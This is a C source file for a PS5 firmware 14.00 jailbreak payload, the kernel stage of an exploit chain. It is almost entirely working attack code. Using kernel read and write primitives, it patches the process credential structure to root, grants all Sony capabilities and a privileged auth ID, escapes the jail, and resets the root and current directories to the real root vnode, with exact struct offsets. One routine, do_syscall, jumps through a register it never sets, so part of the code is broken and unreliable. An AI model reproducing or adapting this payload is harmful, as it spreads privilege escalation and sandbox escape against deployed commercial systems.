/*
 * MarHEN — PS5 14.00 Jailbreak Payload (Fat PS5 / CFI-1000)
 *
 * Freestanding ELF64 payload loaded by probe730's ELF loader.
 * Entry: hb_payload(ctx) with rdi = pointer to marhen_ctx.
 * Returns 0x4a42524b ("JBRK") on success, 0xdeadbeef on failure.
 *
 * The JS side (probe730) must populate the ctx with:
 *   - syscall_wrapper, notify_fn (from existing proof payload)
 *   - Kernel addresses: proc, ucred, filedesc (found by JS via fake-file reads)
 *   - Kernel globals: prison0_addr, rootvnode_addr (computed from slide + offsets)
 *   - KASLR slide
 *
 * The payload performs:
 *   1. Verify ctx sanity (magic, proc, ucred)
 *   2. ucred patch: uid/ruid/svuid=0, prison=prison0, caps=-1, authid, sceAttr
 *   3. filedesc patch: fd_rdir/fd_cdir = rootvnode
 *   4. Verify patches via getuid/is_in_sandbox syscalls
 *   5. Notify result
 *
 * Compile: clang -target x86_64-unknown-freebsd -ffreestanding -nostdlib
 *          -Wl,--no-dynamic-linker -Wl,-T,marhen.ld -o marhen.elf marhen_payload.c
 */

typedef unsigned long      u64;
typedef unsigned int       u32;
typedef unsigned short     u16;
typedef unsigned char      u8;
typedef long               s64;

/* ------------------------------------------------------------------ */
/*  Syscall wrapper — calls libkernel's syscall stub via fn pointer   */
/* ------------------------------------------------------------------ */

/* 6-arg syscall: rax=id, args in rdi/rsi/rdx/rcx/r8/r9 */
__attribute__((naked)) u64 do_syscall(u64 wrapper, u64 id,
                                      u64 a1, u64 a2, u64 a3,
                                      u64 a4, u64 a5, u64 a6) {
  __asm__ volatile(
    /* wrapper is in rdi, id in rsi, a1 in rdx, a2 in rcx, a3 in r8, a4 in r9 */
    /* stack args: a5 at [rsp+8], a6 at [rsp+16] (after return addr) */
    "mov  %rsi, %rax\n\t"       /* rax = syscall number */
    "mov  %rdx, %rdi\n\t"       /* rdi = a1 */
    "mov  %rcx, %rsi\n\t"       /* rsi = a2 */
    "mov  %r8,  %rdx\n\t"       /* rdx = a3 */
    "mov  %r9,  %rcx\n\t"       /* rcx = a4 */
    /* a5, a6 would need stack manipulation — omit for now (unused) */
    "jmp  *%r10\n\t"            /* tail-call wrapper (saved below) */
  );
}

/* 2-arg fast syscall for simple calls like getpid, getuid */
__attribute__((naked)) u64 syscall2(u64 wrapper, u64 id) {
  __asm__ volatile(
    "mov  %rdi, %r10\n\t"       /* save wrapper */
    "mov  %rsi, %rax\n\t"       /* rax = syscall number */
    "xor  %edi, %edi\n\t"       /* rdi = 0 */
    "xor  %esi, %esi\n\t"       /* rsi = 0 */
    "xor  %edx, %edx\n\t"       /* rdx = 0 */
    "jmp  *%r10\n\t"            /* tail-call wrapper */
  );
}

/* 4-arg syscall for notify, ioctl, etc. */
__attribute__((naked)) u64 syscall4(u64 wrapper, u64 id,
                                    u64 a1, u64 a2, u64 a3, u64 a4) {
  __asm__ volatile(
    "mov  %rdi, %r10\n\t"       /* save wrapper */
    "mov  %rsi, %rax\n\t"       /* rax = syscall number */
    "mov  %rdx, %rdi\n\t"       /* rdi = a1 */
    "mov  %rcx, %rsi\n\t"       /* rsi = a2 */
    "mov  %r8,  %rdx\n\t"       /* rdx = a3 */
    "mov  %r9,  %rcx\n\t"       /* rcx = a4 */
    "jmp  *%r10\n\t"
  );
}

typedef u64 (*notify_fn_t)(u64, u64, u64, u64);

/* ------------------------------------------------------------------ */
/*  Extended context — populated by probe730 JS before ELF call       */
/* ------------------------------------------------------------------ */

struct marhen_ctx {
  /* 0x00 */ u64 magic;             /* 0x4d415248454e0001 "MARHEN\0\1" */
  /* 0x08 */ u64 out;               /* writable stage address for results */
  /* 0x10 */ u64 result;            /* payload writes result code here */
  /* 0x18 */ u64 syscall_wrapper;   /* libkernel syscall stub address */
  /* 0x20 */ u64 notify_fn;         /* libkernel notification function */
  /* 0x28 */ u64 notify_req;        /* pre-built notification request buffer */
  /* 0x30 */ u64 pid;               /* our PID (from getpid) */

  /* Kernel addresses — computed by JS from slide + static offsets */
  /* 0x38 */ u64 proc_addr;         /* our proc struct (found by JS fake-file read) */
  /* 0x40 */ u64 ucred_addr;        /* our ucred (read from proc+0x40 by JS) */
  /* 0x48 */ u64 filedesc_addr;     /* our filedesc (read from proc+0x48 by JS) */

  /* Kernel globals — slide-adjusted */
  /* 0x50 */ u64 prison0_addr;      /* &prison0 */
  /* 0x58 */ u64 rootvnode_val;     /* *rootvnode (the vnode ptr, not &rootvnode) */

  /* kRW function pointers — JS-provided callbacks or ioctl-based */
  /* 0x60 */ u64 kread32_fn;        /* u32 (*)(u64 addr) — kernel read 32-bit */
  /* 0x68 */ u64 kwrite32_fn;       /* void (*)(u64 addr, u32 val) — kernel write 32 */
  /* 0x70 */ u64 kread64_fn;        /* u64 (*)(u64 addr) — kernel read 64-bit */
  /* 0x78 */ u64 kwrite64_fn;       /* void (*)(u64 addr, u64 val) — kernel write 64 */

  /* Results — written by payload */
  /* 0x80 */ u64 old_uid;
  /* 0x88 */ u64 old_caps0;
  /* 0x90 */ u64 old_caps1;
  /* 0x98 */ u64 old_prison;
  /* 0xA0 */ u64 old_authid;
  /* 0xA8 */ u64 old_rdir;
  /* 0xB0 */ u64 old_cdir;
  /* 0xB8 */ u64 new_uid;           /* getuid after patch (expect 0) */
  /* 0xC0 */ u64 sandbox_after;     /* is_in_sandbox after patch (expect 0) */
  /* 0xC8 */ u64 patch_status;      /* bitmask of completed patches */
  /* 0xD0 */ u64 error_code;        /* nonzero = which step failed */
};

#define MARHEN_MAGIC       0x4d415248454e0001UL
#define MARHEN_RET_OK      0x4a42524bUL  /* "JBRK" */
#define MARHEN_RET_FAIL    0xdeadbeefUL

/* ucred field offsets (confirmed from 14.22 decomps, stable across 14.xx) */
#define CR_UID       0x04   /* cr_uid: effective UID (u32) */
#define CR_RUID      0x08   /* cr_ruid: real UID (u32) */
#define CR_SVUID     0x0C   /* cr_svuid: saved UID (u32) */
#define CR_PRISON    0x30   /* cr_prison: jail pointer (u64) */
#define CR_AUTHID    0x58   /* cr_sceAuthId (u64) */
#define CR_CAPS0     0x60   /* cr_sceCaps[0] (u64) */
#define CR_CAPS1     0x68   /* cr_sceCaps[1] (u64) */
#define CR_SCEATTR   0x83   /* cr_sceAttr (u8, set bit 7) */

/* filedesc offsets */
#define FD_RDIR      0x08   /* fd_rdir: root vnode (u64) */
#define FD_CDIR      0x10   /* fd_cdir: current dir vnode (u64) */

/* patch_status bitmask */
#define PS_UID       (1 << 0)
#define PS_RUID      (1 << 1)
#define PS_SVUID     (1 << 2)
#define PS_PRISON    (1 << 3)
#define PS_CAPS0     (1 << 4)
#define PS_CAPS1     (1 << 5)
#define PS_AUTHID    (1 << 6)
#define PS_SCEATTR   (1 << 7)
#define PS_FD_RDIR   (1 << 8)
#define PS_FD_CDIR   (1 << 9)
#define PS_VERIFIED  (1 << 10)

/* Sony auth ID for highest-privilege identity */
#define SONY_AUTHID  0x4800000000000007UL

/* ------------------------------------------------------------------ */
/*  kRW wrappers — call through ctx function pointers                 */
/* ------------------------------------------------------------------ */

static inline u32 kread32(struct marhen_ctx *c, u64 addr) {
  typedef u32 (*kr32_t)(u64);
  return ((kr32_t)c->kread32_fn)(addr);
}

static inline u64 kread64(struct marhen_ctx *c, u64 addr) {
  typedef u64 (*kr64_t)(u64);
  return ((kr64_t)c->kread64_fn)(addr);
}

static inline void kwrite32(struct marhen_ctx *c, u64 addr, u32 val) {
  typedef void (*kw32_t)(u64, u32);
  ((kw32_t)c->kwrite32_fn)(addr, val);
}

static inline void kwrite64(struct marhen_ctx *c, u64 addr, u64 val) {
  typedef void (*kw64_t)(u64, u64);
  ((kw64_t)c->kwrite64_fn)(addr, val);
}

/* ------------------------------------------------------------------ */
/*  Jailbreak payload                                                 */
/* ------------------------------------------------------------------ */

__attribute__((section(".text.entry"), used))
u64 hb_payload(struct marhen_ctx *c) {
  volatile u64 *out = (volatile u64 *)c->out;
  c->patch_status = 0;
  c->error_code = 0;

  /* ---- Sanity checks ---- */
  if (c->magic != MARHEN_MAGIC) {
    c->error_code = 1;
    return MARHEN_RET_FAIL;
  }
  if (!c->ucred_addr || !c->filedesc_addr || !c->prison0_addr || !c->rootvnode_val) {
    c->error_code = 2;
    return MARHEN_RET_FAIL;
  }
  if (!c->kread32_fn || !c->kwrite32_fn || !c->kread64_fn || !c->kwrite64_fn) {
    c->error_code = 3;
    return MARHEN_RET_FAIL;
  }

  u64 ucred = c->ucred_addr;
  u64 fd    = c->filedesc_addr;

  /* ---- Save old values ---- */
  c->old_uid    = kread32(c, ucred + CR_UID);
  c->old_caps0  = kread64(c, ucred + CR_CAPS0);
  c->old_caps1  = kread64(c, ucred + CR_CAPS1);
  c->old_prison = kread64(c, ucred + CR_PRISON);
  c->old_authid = kread64(c, ucred + CR_AUTHID);
  c->old_rdir   = kread64(c, fd + FD_RDIR);
  c->old_cdir   = kread64(c, fd + FD_CDIR);

  /* ---- PHASE 1: ucred patches ---- */

  /* cr_uid = 0 (effective UID → root) */
  kwrite32(c, ucred + CR_UID, 0);
  c->patch_status |= PS_UID;

  /* cr_ruid = 0 (real UID → root) */
  kwrite32(c, ucred + CR_RUID, 0);
  c->patch_status |= PS_RUID;

  /* cr_svuid = 0 (saved UID → root) */
  kwrite32(c, ucred + CR_SVUID, 0);
  c->patch_status |= PS_SVUID;

  /* cr_prison = prison0 (escape jail) */
  kwrite64(c, ucred + CR_PRISON, c->prison0_addr);
  c->patch_status |= PS_PRISON;

  /* cr_sceCaps[0] = -1 (all Sony capabilities) */
  kwrite64(c, ucred + CR_CAPS0, 0xFFFFFFFFFFFFFFFFUL);
  c->patch_status |= PS_CAPS0;

  /* cr_sceCaps[1] = -1 */
  kwrite64(c, ucred + CR_CAPS1, 0xFFFFFFFFFFFFFFFFUL);
  c->patch_status |= PS_CAPS1;

  /* cr_sceAuthId = highest privilege Sony identity */
  kwrite64(c, ucred + CR_AUTHID, SONY_AUTHID);
  c->patch_status |= PS_AUTHID;

  /* cr_sceAttr |= 0x80 (bit 7) */
  u8 attr = (u8)kread32(c, ucred + CR_SCEATTR);
  kwrite32(c, ucred + CR_SCEATTR, (u32)(attr | 0x80));
  c->patch_status |= PS_SCEATTR;

  /* ---- PHASE 2: filesystem escape ---- */

  /* fd_rdir = rootvnode (real root, not chroot) */
  kwrite64(c, fd + FD_RDIR, c->rootvnode_val);
  c->patch_status |= PS_FD_RDIR;

  /* fd_cdir = rootvnode (current directory = real root) */
  kwrite64(c, fd + FD_CDIR, c->rootvnode_val);
  c->patch_status |= PS_FD_CDIR;

  /* ---- PHASE 3: verify ---- */

  /* getuid — should return 0 after ucred patch */
  u64 uid = syscall2(c->syscall_wrapper, 24); /* SYS_getuid = 24 */
  c->new_uid = uid;

  /* is_in_sandbox — should return 0 after prison escape */
  u64 sandbox = syscall2(c->syscall_wrapper, 585); /* SYS_is_in_sandbox = 585 */
  c->sandbox_after = sandbox;

  if (uid == 0 && sandbox == 0) {
    c->patch_status |= PS_VERIFIED;
  }

  /* ---- Notify ---- */
  if (c->notify_fn && c->notify_req) {
    ((notify_fn_t)c->notify_fn)(0, c->notify_req, 0xc30, 0);
  }

  /* Write magic to output for probe730 verification */
  *out = MARHEN_MAGIC;
  c->result = c->patch_status;

  return (uid == 0) ? MARHEN_RET_OK : MARHEN_RET_FAIL;
}
